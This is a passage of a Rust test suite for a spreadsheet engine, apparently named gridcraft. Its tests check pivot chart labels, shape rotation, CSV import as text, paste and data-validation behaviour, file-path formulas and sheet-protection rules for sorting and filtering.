    assert_eq!(s.doc().unwrap().wb.sheet(0).unwrap().charts[0].series[0].name.as_deref(), Some("([0]!Title)"));
    s.execute("formulas.defineName", json!({"name": "RenamedTitle", "oldName": "Title", "refersTo": refs[0].0})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "Renamed"})).unwrap();
    let renamed = resolved(&s);
    assert_eq!(renamed.series[0].name, "Renamed", "the renamed title still reads its cell");
    assert_eq!(renamed.series[1].name, before.series[1].name, "renaming a name leaves the quoted title literal");
    let saved = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    s.execute("file.open", json!({"name": "renamed-pivot.xlsx", "base64": crate::io::base64_encode(&saved)})).unwrap();
    assert_eq!(resolved(&s), renamed);
    s.execute("formulas.defineName", json!({"name": "RenamedTitle", "oldName": "RenamedTitle", "scope": "Sheet1", "refersTo": refs[0].0})).unwrap();
    assert_eq!(resolved(&s), renamed, "moving the workbook name to the chart sheet preserves the binding");
    s.execute("formulas.defineName", json!({"name": "WorkbookTitle", "oldName": "RenamedTitle", "oldScope": "Sheet1", "refersTo": refs[0].0}))
        .unwrap();
    assert_eq!(resolved(&s), renamed, "moving and renaming the sheet name preserves the binding");
}

#[test]
fn a_multi_level_pivot_chart_draws_one_label_per_point_after_saves() {
    use gridcraft_model::{Anchor, Chart, ChartKind, LegendPos, Series, Workbook};
    // Two levels of row labels in A4:B7, the outer one (country) on the left, as a PivotChart
    // opened from a file keeps them when the innermost column holds its cache.
    let mut wb = Workbook::new();
    let sh = wb.sheet_mut(0).unwrap();
    sh.name = "Graph".into();
    sh.set_value(CellRef::new(2, 2), Value::from("Total"));
    for (i, (outer, inner)) in [("Canada", "Ottawa"), ("", "Toronto"), ("USA", "Boston"), ("", "NYC")].iter().enumerate() {
        let r = 3 + i as u32;
        if !outer.is_empty() {
            sh.set_value(CellRef::new(r, 0), Value::from(*outer));
        }
        sh.set_value(CellRef::new(r, 1), Value::from(*inner));
        sh.set_value(CellRef::new(r, 2), Value::Number(i as f64 + 1.0));
    }
    sh.charts.push(Chart {
        id: 1,
        kind: ChartKind::ColumnClustered,
        anchor: Anchor { cell: CellRef::new(0, 5), width: 480.0, height: 300.0, ..Anchor::default() },
        title: None,
        series: vec![Series {
            name: Some("Graph!$C$3".into()),
            categories: Some("Graph!$A$4:$B$7".into()),
            values: "Graph!$C$4:$C$7".into(),
            innermost_categories: true,
            ..Series::default()
        }],
        legend: LegendPos::Bottom,
        data_labels: false,
        data_table: None,
        gridlines: true,
        style: 2,
        x_title: None,
        y_title: None,
        source: None,
        by_rows: false,
        pivot: Some("Graph!PivotTable1".into()),
        first_slice_angle: 0,
        hole_size: 50,
    });
    let labels = ["Ottawa", "Toronto", "Boston", "NYC"];
    for _ in 0..2 {
        wb = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(&wb).unwrap()).unwrap().0;
        let ch = &wb.sheet(0).unwrap().charts[0];
        let s = &ch.series[0];
        assert_eq!((s.name.as_deref(), s.categories.as_deref(), s.innermost_categories), (Some("Graph!$C$3"), Some("Graph!$A$4:$B$7"), true));
        assert_eq!(gridcraft_chart::resolve(&wb, 0, ch).categories, labels);
    }
}

#[test]
fn object_move_refuses_to_rotate_ink() {
    let mut s = s();
    let id = s.execute("draw.stroke", json!({"points": [[0, 0], [30, 20], [60, 5]]})).unwrap()["shape"].clone();
    assert!(s.execute("object.move", json!({"kind": "shape", "id": id, "rotation": 45})).is_err());
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].rotation, 0.0);
}

#[test]
fn object_move_rotates_shapes_only() {
    let mut s = s();
    let id = s.execute("insert.shape", json!({"kind": "rectangle"})).unwrap()["shape"].clone();
    s.execute("object.move", json!({"kind": "shape", "id": id, "rotation": -30})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].rotation, 330.0);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().shapes[0].rotation, 0.0);
    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    let chart = s.execute("insert.chart", json!({"type": "column"})).unwrap()["chart"].clone();
    assert!(s.execute("object.move", json!({"kind": "chart", "id": chart, "rotation": 45})).is_err());
}

#[test]
fn object_move_rotation_respects_sheet_protection() {
    let mut s = s();
    let id = s.execute("insert.shape", json!({"kind": "rectangle", "at": "A1"})).unwrap()["shape"].clone();
    let id_num = id.as_u64().unwrap() as u32;
    let shape_state = |session: &Session| {
        let doc = session.doc().unwrap();
        let shape = doc.wb.active().unwrap().shapes.iter().find(|shape| shape.id == id_num).unwrap();
        (shape.anchor, shape.rotation)
    };

    // Rotation remains available on an unprotected sheet.
    s.execute("object.move", json!({"kind": "shape", "id": id_num, "at": "B2", "rotation": 45})).unwrap();
    let (anchor, rotation) = shape_state(&s);
    assert_eq!(rotation, 45.0);
    assert_eq!(anchor.cell, CellRef::parse("B2").unwrap());
    s.execute("edit.undo", json!({})).unwrap();

    s.execute("review.protectSheet", json!({})).unwrap();
    let before = shape_state(&s);
    let undo_len = s.doc().unwrap().undo.len();

    let result = s.execute("object.move", json!({"kind": "shape", "id": id_num, "at": "C3", "rotation": 90}));
    assert!(result.is_err(), "rotation should be rejected on a protected sheet");
    assert_eq!(shape_state(&s), before, "a rejected rotation leaves the shape unchanged");
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
}

#[test]
fn editing_quote_prefixed_text_keeps_it_text() {
    let mut s = s();
    for (i, input) in ["'00123", "'=1+1", "'TRUE", "''abc"].iter().enumerate() {
        let cell = format!("A{}", i + 1);
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        let at = CellRef::parse(&cell).unwrap();
        let before = v(&s, &cell);
        let edit = {
            let d = s.doc().unwrap();
            crate::display::edit_text(&d.wb, d.wb.active().unwrap(), at)
        };
        assert_eq!(&edit, input, "edit text of {cell}");
        // Committing the editor unchanged leaves the cell as it was.
        s.execute("cell.set", json!({"cell": cell, "input": edit})).unwrap();
        assert_eq!(v(&s, &cell), before, "{cell}");
    }
    // Plain text is shown as typed, without a prefix.
    s.execute("cell.set", json!({"cell": "B1", "input": "hello"})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(crate::display::edit_text(&d.wb, d.wb.active().unwrap(), CellRef::parse("B1").unwrap()), "hello");
}
#[test]
fn csv_as_text_keeps_identifier_columns_as_written() {
    let csv = "gtin,zip,flag,day\n8435392892278,01234,TRUE,2026-03-04\n";
    let open = |s: &mut Session, extra: serde_json::Value| {
        let mut p = json!({"name": "feed.csv", "base64": crate::io::base64_encode(csv.as_bytes())});
        if let (Some(p), Some(extra)) = (p.as_object_mut(), extra.as_object()) {
            p.extend(extra.clone());
        }
        s.execute("file.open", p).unwrap();
    };
    let value = |s: &mut Session, cell: &str| s.execute("cell.get", json!({"cell": cell})).unwrap()["value"].clone();
    // By default fields are typed like typed input: the leading zero is lost and the GTIN is a number.
    let mut s = s();
    open(&mut s, json!({}));
    assert!(value(&mut s, "A2").is_number());
    assert_eq!(value(&mut s, "B2").as_f64(), Some(1234.0));
    // With csvAsText every field stays the text the file holds, and saves back unchanged.
    let mut s = self::s();
    open(&mut s, json!({"csvAsText": true}));
    for (cell, text) in [("A2", "8435392892278"), ("B2", "01234"), ("C2", "TRUE"), ("D2", "2026-03-04")] {
        assert_eq!(value(&mut s, cell), json!(text), "{cell}");
    }
    let saved = s.execute("file.saveBytes", json!({"format": "csv"})).unwrap();
    assert_eq!(crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap(), csv.replace('\n', "\r\n").as_bytes());
}

fn validation_areas(s: &Session) -> Vec<String> {
    let sh = s.doc().unwrap().wb.active().unwrap();
    let mut out: Vec<String> = sh.validations.iter().map(|dv| dv.ranges.iter().map(|r| r.a1()).collect::<Vec<_>>().join(" ")).collect();
    out.sort();
    out
}

/// ft-3ir.10.16: pasting whole columns walked every one of their 1,048,576 rows and added one
/// single-cell validation rule per pasted cell, re-cutting every rule each time (the fuzz run
/// aborted on a 34 GB allocation). Validation now pastes as ranges and only cells that hold
/// something are visited.
#[test]
fn whole_column_paste_with_validation_works_on_ranges() {
    let mut s = s();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    s.execute("cell.set", json!({"cell": "C1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "D1048576", "input": "2"})).unwrap();
    s.execute("cell.set", json!({"cell": "F100", "input": "old"})).unwrap();
    s.execute("data.validation", json!({"range": "C:C", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("data.validation", json!({"range": "F:H", "type": "list", "formula1": "\"a,b\""})).unwrap();
    s.execute("edit.copy", json!({"range": "C:D"})).unwrap();
    s.execute("edit.paste", json!({"at": "F1"})).unwrap();
    assert_eq!(v(&s, "F1"), Value::Number(1.0));
    assert_eq!(v(&s, "G1048576"), Value::Number(2.0));
    assert_eq!(v(&s, "F100"), Value::Empty, "the whole column is replaced, below the copied text too");
    // One rule per copied rule, over whole columns; G (D had no rule) has none; H keeps the list.
    assert_eq!(validation_areas(&s), ["C:C", "F:F", "H:H"]);
    assert!(!ok(&mut s, "F500", "-1"));
    assert!(ok(&mut s, "G500", "anything"));
    assert!(!ok(&mut s, "H500", "c"));
    assert_eq!(s.doc().unwrap().selection.a1(), "F:G");
    // Undo gives the list back over F:H.
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(validation_areas(&s), ["C:C", "F:H"]);
    assert_eq!(v(&s, "F100"), Value::Text("old".into()));
}

/// Paste Link of whole columns links the cells the columns hold, wherever they start.
#[test]
fn paste_link_of_whole_columns_links_the_used_rows() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "C5", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "C6", "input": "2"})).unwrap();
    s.execute("edit.copy", json!({"range": "C:C"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "all", "link": true, "at": "F1"})).unwrap();
    assert_eq!(v(&s, "F1"), Value::Number(0.0), "a link to a blank cell reads 0");
    assert_eq!(v(&s, "F5"), Value::Number(1.0));
    assert_eq!(v(&s, "F6"), Value::Number(2.0));
    assert_eq!(s.execute("cell.get", json!({"cell": "F5"})).unwrap()["input"], json!("=C5"));
}

/// A transposed paste clears the destination cells that line up with blank source cells.
#[test]
fn transposed_paste_clears_destination_cells_under_blank_source_cells() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "3"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "4"})).unwrap();
    s.execute("cell.set", json!({"cell": "E2", "input": "old"})).unwrap();
    s.execute("cell.set", json!({"cell": "F1", "input": "older"})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:B2"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "E1"})).unwrap();
    assert_eq!(v(&s, "E1"), Value::Number(1.0));
    assert_eq!(v(&s, "E2"), Value::Empty, "B1 was blank");
    assert_eq!(v(&s, "F1"), Value::Number(3.0));
    assert_eq!(v(&s, "F2"), Value::Number(4.0));
}

/// A copy tiled over a larger selection clears the non-blank destination cells under its blanks,
/// in every tile.
#[test]
fn tiled_paste_clears_destination_cells_under_blank_source_cells() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "x"})).unwrap();
    s.execute("cell.set", json!({"cell": "C4", "input": "y"})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A2"})).unwrap();
    s.execute("selection.set", json!({"range": "C1:C4"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(v(&s, "C1"), Value::Number(1.0));
    assert_eq!(v(&s, "C2"), Value::Empty);
    assert_eq!(v(&s, "C3"), Value::Number(1.0));
    assert_eq!(v(&s, "C4"), Value::Empty);
}

/// #3934: a row copied into a taller, narrower selection repeats down every selected row at the
/// copy's width, as in Excel; a column copied into a wider, shorter one repeats across.
#[test]
fn paste_into_a_narrower_selection_repeats_the_copy_down_its_rows() {
    for dest in ["A3:A6", "A3:B6"] {
        let mut s = s();
        s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2]]})).unwrap();
        s.execute("edit.copy", json!({"range": "A1:B1"})).unwrap();
        s.execute("selection.set", json!({"range": dest})).unwrap();
        let r = s.execute("edit.paste", json!({})).unwrap();
        assert_eq!(r["pasted"], json!("A3:B6"), "{dest}");
        for row in 3..=6 {
            assert_eq!(v(&s, &format!("A{row}")), Value::Number(1.0), "{dest} row {row}");
            assert_eq!(v(&s, &format!("B{row}")), Value::Number(2.0), "{dest} row {row}");
        }
        assert_eq!(v(&s, "A2"), Value::Empty);
        assert_eq!(v(&s, "A7"), Value::Empty);
    }
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2]]})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A2"})).unwrap();
    s.execute("selection.set", json!({"range": "C1:F1"})).unwrap();
    let r = s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(r["pasted"], json!("C1:F2"));
    for col in ["C", "D", "E", "F"] {
        assert_eq!(v(&s, &format!("{col}1")), Value::Number(1.0), "{col}1");
        assert_eq!(v(&s, &format!("{col}2")), Value::Number(2.0), "{col}2");
    }
}

/// #3934: repeating a wide copy down a narrow selection writes the copy's width on every row, so
/// the 4,000,000-cell limit on a tiled paste counts that area, not the selection's. Past it the
/// copy is pasted once, as a tiled paste over too large a selection already is.
#[test]
fn a_row_repeated_down_a_narrow_selection_is_bounded_by_the_area_it_fills() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1]]})).unwrap();
    s.execute("range.setValues", json!({"range": "P1", "values": [[2]]})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:P1"})).unwrap();
    // 300,000 rows selected, 4,800,000 cells once the copy's 16 columns are repeated down them.
    s.execute("selection.set", json!({"range": "A3:A300002"})).unwrap();
    let r = s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(r["pasted"], json!("A3:P3"));
    assert_eq!(v(&s, "P3"), Value::Number(2.0));
    assert_eq!(v(&s, "A4"), Value::Empty);
}

/// Excel refuses a paste that would run off the sheet rather than pasting part of it: whole
/// columns below row 1, whole rows right of column A, a whole column transposed, or a block at
/// the last row or column.
#[test]
fn paste_that_does_not_fit_on_the_sheet_is_refused() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "C1", "values": [[1, 2], [3, 4]]})).unwrap();
    s.execute("cell.set", json!({"cell": "A15", "input": "x"})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    s.execute("edit.copy", json!({"range": "C:D"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "B8"})).is_err());
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "A1"})).is_err());
    s.execute("edit.copy", json!({"range": "15:15"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "AN17"})).is_err());
    s.execute("edit.copy", json!({"range": "C1:D2"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "XFD1"})).is_err());
    assert!(s.execute("edit.paste", json!({"at": "A1048576"})).is_err());
    s.execute("edit.cut", json!({"range": "C1:D2"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "XFD1"})).is_err());
    let after = s.doc().unwrap().wb.clone();
    assert_eq!(after.active().unwrap().cells.len(), before.active().unwrap().cells.len());
    assert_eq!(v(&s, "C1"), Value::Number(1.0));
    // Whole rows still paste at column A, whole columns at row 1.
    s.execute("edit.copy", json!({"range": "15:15"})).unwrap();
    s.execute("edit.paste", json!({"at": "A20"})).unwrap();
    assert_eq!(v(&s, "A20"), Value::Text("x".into()));
}

/// Paste visits only cells that hold something on either side: a blank copied cell still clears
/// (or reformats) a destination cell that holds something, and blank onto blank stays blank, even
/// with an operation (Excel leaves it empty rather than writing 0).
#[test]
fn paste_blank_cells_clear_destination_and_blank_onto_blank_stays_blank() {
    let mut s = s();
    let has_cell = |s: &Session, a: &str| s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse(a).unwrap()).is_some();
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    s.execute("cell.set", json!({"cell": "D2", "input": "7"})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A3"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "values", "operation": "add", "at": "D1"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Number(5.0));
    assert_eq!(v(&s, "D2"), Value::Number(7.0));
    assert!(!has_cell(&s, "D3"), "blank + blank stays blank");
    s.execute("cell.set", json!({"cell": "F2", "input": "old"})).unwrap();
    s.execute("edit.paste", json!({"at": "F1"})).unwrap();
    assert_eq!(v(&s, "F1"), Value::Number(5.0));
    assert!(!has_cell(&s, "F2"), "a blank copied cell clears the destination");
    s.execute("home.bold", json!({"range": "H2"})).unwrap();
    assert!(has_cell(&s, "H2"));
    s.execute("edit.pasteSpecial", json!({"what": "formats", "at": "H1"})).unwrap();
    assert!(!has_cell(&s, "H2"), "a blank copied cell's format replaces the bold");
}

/// Validation pastes over the whole pasted area (a blank copied cell's rule included, as Excel
/// does), and cuts only the pasted cells out of a rule the block lands inside.
#[test]
fn paste_validation_covers_the_pasted_area_as_ranges() {
    let mut s = s();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "6"})).unwrap();
    s.execute("data.validation", json!({"range": "A1:A3", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("data.validation", json!({"range": "D1:D3", "type": "list", "formula1": "\"x,y\""})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A3"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "all", "skipBlanks": true, "at": "D1"})).unwrap();
    assert!(!ok(&mut s, "D2", "-1"), "the blank copied cell's rule is pasted too");
    assert!(ok(&mut s, "D2", "3"));
    assert_eq!(validation_areas(&s), ["A1:A3", "D1:D3"]);

    // A block with a rule on its middle cells pasted inside a bigger list rule.
    let mut s = self::s();
    s.execute("data.validation", json!({"range": "A2:A3", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("data.validation", json!({"range": "C1:E10", "type": "list", "formula1": "\"p,q\""})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A4"})).unwrap();
    s.execute("edit.paste", json!({"at": "D4"})).unwrap();
    assert_eq!(validation_areas(&s), ["A2:A3", "C1:E3 C4:C7 E4:E7 C8:E10", "D5:D6"]);
    assert!(ok(&mut s, "D4", "anything"));
    assert!(!ok(&mut s, "D5", "-1"));
    assert!(!ok(&mut s, "D3", "z"));

    // One copied cell tiled over a selection is one rule over the selection.
    s.execute("edit.copy", json!({"range": "A2"})).unwrap();
    s.execute("selection.set", json!({"range": "G1:G4"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert!(validation_areas(&s).contains(&"G1:G4".to_string()));
}

/// Paste Special > Validation, checked against Excel 16.0: A1 has a list rule, A2 is blank with a
/// whole-number rule, A3 is blank with no rule, over C1:C3 that hold a decimal rule. With Skip
/// Blanks a blank source cell that has a rule still pastes it, and one without keeps the
/// destination's rule; without it the destination's rule is cleared.
#[test]
fn paste_validation_skip_blanks_keeps_rules_under_blank_cells_without_one() {
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    for skip in [true, false] {
        let mut s = s();
        s.execute("data.validation", json!({"range": "A1", "type": "list", "formula1": "\"x,y\""})).unwrap();
        s.execute("data.validation", json!({"range": "A2", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
        s.execute("data.validation", json!({"range": "C1:C3", "type": "decimal", "operator": "greater", "formula1": "0"})).unwrap();
        s.execute("edit.copy", json!({"range": "A1:A3"})).unwrap();
        s.execute("edit.pasteSpecial", json!({"what": "validation", "skipBlanks": skip, "at": "C1"})).unwrap();
        assert!(!ok(&mut s, "C1", "z"), "C1 gets A1's list rule (skip {skip})");
        assert!(!ok(&mut s, "C2", "1.5"), "C2 gets A2's whole-number rule (skip {skip})");
        assert_eq!(ok(&mut s, "C3", "-1"), !skip, "C3 keeps its decimal rule only when blanks are skipped");
    }
}

/// A big populated Skip Blanks validation paste is not refused for its cell count: only
/// validation areas are limited, and with no rule under the paste nothing is cleared.
#[test]
fn paste_validation_skip_blanks_large_populated_paste() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:A100002", "values": (0..100_002).map(|i| vec![i]).collect::<Vec<_>>()})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A100002"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "validation", "skipBlanks": true, "at": "C1"})).unwrap();
    assert!(validation_areas(&s).is_empty());

    // A destination rule is cleared under every populated source cell. Count the resulting
    // coalesced ranges, not the 100,002 cells that were considered for clearing.
    let mut s = self::s();
    s.execute("range.setValues", json!({"range": "A1:A100002", "values": (0..100_002).map(|i| vec![i]).collect::<Vec<_>>()})).unwrap();
    s.execute("data.validation", json!({"range": "C1:C100002", "type": "list", "formula1": "\"x,y\""})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A100002"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "validation", "skipBlanks": true, "at": "C1"})).unwrap();
    assert!(validation_areas(&s).is_empty());
}

/// A whole-column copy of a filtered range takes only the rows showing, also when they form one
/// block (the hidden rows are all at the end) and the selection covers the whole column.
#[test]
fn whole_column_copy_of_a_filtered_range_leaves_the_hidden_rows_out() {
    for hidden_tail in [false, true] {
        let mut s = s();
        let mut rows = vec![json!(["Val", "Tag"])];
        for i in 2..=11 {
            let hide = if hidden_tail { i >= 8 } else { [3, 5, 7, 9].contains(&i) };
            rows.push(json!([format!("v{i}"), if hide { "hide" } else { "keep" }]));
        }
        s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
        s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
        s.execute("data.filter", json!({})).unwrap();
        s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
        s.execute("cell.set", json!({"cell": "H30", "input": "old"})).unwrap();
        s.execute("edit.copy", json!({"range": "A:B"})).unwrap();
        s.execute("edit.paste", json!({"at": "H1"})).unwrap();
        let col: Vec<Value> = (1..=11).map(|r| v(&s, &format!("H{r}"))).collect();
        let want: Vec<&str> =
            if hidden_tail { vec!["Val", "v2", "v3", "v4", "v5", "v6", "v7"] } else { vec!["Val", "v2", "v4", "v6", "v8", "v10", "v11"] };
        let want: Vec<Value> = want.into_iter().map(Value::from).chain(std::iter::repeat(Value::Empty)).take(11).collect();
        assert_eq!(col, want, "hidden rows stay out of a whole-column copy (hidden tail: {hidden_tail})");
    }
}

#[test]
fn file_properties_returns_only_builtin_fields_with_any_custom_properties() {
    use gridcraft_model::CustomProperties;
    use std::sync::Arc;

    let xml = br#"<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties"/>"#;
    let cases = [("absent", None), ("promoted", Some(CustomProperties::Xml(Arc::from(&xml[..])))), ("XLSX-only", Some(CustomProperties::XlsxOnly))];
    for (case, custom_properties) in cases {
        let mut session = s();
        Arc::make_mut(&mut session.doc_mut().unwrap().wb).props.custom_properties = custom_properties.clone();
        let expected = json!({
            "title": "Budget",
            "subject": "Planning",
            "author": "Author",
            "company": "Company",
            "keywords": "annual",
            "description": "Annual budget",
        });
        assert_eq!(session.execute("file.properties", expected.clone()).unwrap(), expected, "{case}");
        assert_eq!(session.execute("file.properties", json!({})).unwrap(), expected, "{case}");
        assert_eq!(session.doc().unwrap().wb.props.custom_properties, custom_properties, "{case}");
    }
}

/// Open a workbook by path, and `CELL("filename")` names the file it came from, as Excel does;
/// Save As makes the new file the one it names. The sheet-name formula of #1489 depends on it.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn cell_filename_follows_the_file_the_workbook_lives_in() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-cellname-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let name = "=CELL(\"filename\",A1)";
    let sheet_of = "=MID(CELL(\"filename\",A1),FIND(\"]\",CELL(\"filename\",A1))+1,31)";

    // A new workbook has no file: empty, and the sheet-name formula cannot work yet.
    let mut fresh = s();
    fresh.execute("cell.set", json!({"cell": "A1", "input": name})).unwrap();
    fresh.execute("cell.set", json!({"cell": "A2", "input": sheet_of})).unwrap();
    assert_eq!(v(&fresh, "A1"), Value::from(""));
    assert_eq!(v(&fresh, "A2"), Value::Error(gridcraft_core::CellError::Value));

    // Saved: it names the file. `CELL` is volatile, so the cells holding it answer from the next
    // recalculation (F9), the same as every other volatile function; the save itself is not one.
    let first = dir.join("book one.xlsx");
    fresh.execute("file.saveAs", json!({"path": first})).unwrap();
    let sheet = fresh.doc().unwrap().wb.active().unwrap().name.clone();
    // Saving did not leave the workbook looking modified.
    assert!(!fresh.doc().unwrap().is_dirty());
    fresh.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&fresh, "A1"), Value::from(dir.join(format!("[book one.xlsx]{sheet}")).to_string_lossy().into_owned().as_str()));
    assert_eq!(v(&fresh, "A2"), Value::from(sheet.as_str()));

    // Opened from that path in another session: the same answer, from the file alone.
    let mut opened = s();
    opened.execute("file.open", json!({"path": first})).unwrap();
    opened.take_ui_requests();
    assert_eq!(v(&opened, "A2"), Value::from(sheet.as_str()));

    // Save As into another folder: it follows the new file, not the old one.
    let other = dir.join("sub");
    std::fs::create_dir(&other).unwrap();
    opened.execute("file.saveAs", json!({"path": other.join("book two.xlsx")})).unwrap();
    assert!(!opened.doc().unwrap().is_dirty());
    opened.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&opened, "A1"), Value::from(other.join(format!("[book two.xlsx]{sheet}")).to_string_lossy().into_owned().as_str()));

    // Opened from bytes there is no folder, only a name — still splittable on the `]`.
    let saved = opened.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let mut from_bytes = s();
    from_bytes.execute("file.open", json!({"name": "from bytes.xlsx", "base64": saved["base64"]})).unwrap();
    from_bytes.take_ui_requests();
    assert_eq!(v(&from_bytes, "A1"), Value::from(format!("[from bytes.xlsx]{sheet}").as_str()));
    assert_eq!(v(&from_bytes, "A2"), Value::from(sheet.as_str()));

    std::fs::remove_dir_all(dir).unwrap();
}

/// Protect Sheet's Sort and Use AutoFilter tick boxes are obeyed. They were read from the file and
/// written back but never consulted, so a protected sheet could still be sorted and filtered.
///
/// Sorting locked cells stays refused whichever way the box is set, which is Excel's rule too
/// ("users cannot sort ranges that contain locked cells on a protected worksheet"), so the box
/// decides for a range that has been unlocked. An AutoFilter changes no cell's contents, so there
/// the box is the only thing that decides.
#[test]
fn a_protected_sheet_allows_sorting_and_filtering_only_when_it_says_so() {
    let allow = |s: &mut Session, f: fn(&mut gridcraft_model::SheetProtection)| {
        let d = s.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        if let Some(p) = wb.sheet_mut(0).and_then(|sh| sh.protection.as_mut()) {
            f(p);
        }
        d.wb = std::sync::Arc::new(wb);
    };
    // Three rows under a header, and the cells unlocked so that the tick box is what decides.
    let book = || {
        let mut s = s();
        for (c, v) in [("A1", "Head"), ("A2", "2"), ("A3", "1")] {
            s.execute("cell.set", json!({"cell": c, "input": v})).unwrap();
        }
        s.execute("home.lockCell", json!({"range": "A1:A3", "on": false})).unwrap();
        s
    };
    let order = |s: &Session| (v(s, "A2"), v(s, "A3"));

    // Unprotected: both work, so the guard has not made the ordinary case stricter.
    let mut s = book();
    s.execute("data.sortAscending", json!({})).unwrap();
    assert_eq!(order(&s), (Value::Number(1.0), Value::Number(2.0)));
    s.execute("data.filter", json!({})).unwrap();

    // Protected with nothing ticked, which is what Excel's dialog opens with: both refused.
    let mut s = book();
    s.execute("review.protectSheet", json!({})).unwrap();
    for (cmd, args) in [
        ("data.sortAscending", json!({})),
        ("data.sortDescending", json!({})),
        // Sort… needs a key to be a sort at all: with none it does nothing either way.
        ("data.sort", json!({"keys": [{"column": "A", "order": "asc"}]})),
        ("data.filter", json!({})),
        ("data.filterBy", json!({})),
    ] {
        let e = s.execute(cmd, args).expect_err(cmd).to_string();
        assert!(e.contains("protected sheet"), "{cmd}: {e}");
    }
    // Refused, not half-applied: the rows are where they were.
    assert_eq!(order(&s), (Value::Number(2.0), Value::Number(1.0)));
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().autofilter.is_none());

    // Sort ticked: sorting works on the unlocked range; filtering is still refused.
    let mut s = book();
    s.execute("review.protectSheet", json!({})).unwrap();
    allow(&mut s, |p| p.sort = true);
    s.execute("data.sortAscending", json!({})).unwrap();
    assert_eq!(order(&s), (Value::Number(1.0), Value::Number(2.0)), "sorted under the header");
    assert!(s.execute("data.filter", json!({})).is_err(), "Use AutoFilter is still off");

    // Use AutoFilter ticked: the filter goes on, and sorting is refused.
    let mut s = book();
    s.execute("review.protectSheet", json!({})).unwrap();
    allow(&mut s, |p| p.autofilter = true);
    s.execute("data.filter", json!({})).unwrap();
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().autofilter.is_some(), "the AutoFilter is on");
    assert!(s.execute("data.sortAscending", json!({})).is_err(), "Sort is still off");
    // Unprotecting gives sorting back.
    s.execute("review.unprotectSheet", json!({})).unwrap();
